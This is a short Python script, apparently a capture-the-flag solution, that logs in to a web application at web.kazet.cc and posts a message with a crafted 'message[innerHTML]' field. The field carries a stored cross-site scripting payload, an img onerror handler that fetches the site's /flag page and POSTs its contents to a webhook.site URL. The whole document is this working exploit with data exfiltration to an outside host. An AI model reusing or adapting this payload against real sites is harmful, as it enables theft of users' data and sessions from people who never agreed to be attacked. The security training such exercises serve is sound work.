import requests

session = requests.Session()

USERNAME = "test123456test123456"
PASSWORD = "test123456test123456"

session = requests.Session()
r = session.post("https://web.kazet.cc:52025/login/", data={"username": USERNAME, "password": PASSWORD})
print(f"Session made: {r.status_code}")

url = "https://web.kazet.cc:52025/create/"

payload = {
    "title": "x",
    "message": "y",
    "message[innerHTML]": "<img src=x onerror=\"fetch('https://web.kazet.cc:52025/flag').then(function(r){return r.text()}).then(function(s){return fetch('https://webhook.site/8b9126a4-5222-4efe-81fb-46f5b8693b1f',{'method':'POST','body': s})})\" >"
}

response = session.post(url, data=payload, timeout=10)

print("Status:", response.status_code)
print("Response headers:", response.headers)
print("Response body:")
print(response.text)
